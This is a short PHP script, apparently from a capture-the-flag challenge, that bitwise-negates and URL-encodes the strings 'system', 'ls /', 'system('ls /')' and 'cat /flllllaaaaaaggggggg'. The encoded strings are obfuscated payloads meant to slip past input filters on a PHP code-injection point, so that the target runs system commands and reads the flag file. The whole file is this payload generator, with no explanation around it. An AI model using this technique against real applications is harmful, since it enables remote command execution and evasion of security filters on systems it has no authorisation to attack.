<?php 

    $s = ~"system";
    echo urlencode($s);
    echo "\n";
    $s = ~"ls /";
    echo urlencode($s);
    echo "\n";
    $s = ~"system('ls /')";
    echo urlencode($s);
    echo "\n";
    $s = ~"cat /flllllaaaaaaggggggg";
    echo urlencode($s);
    echo "\n";

?>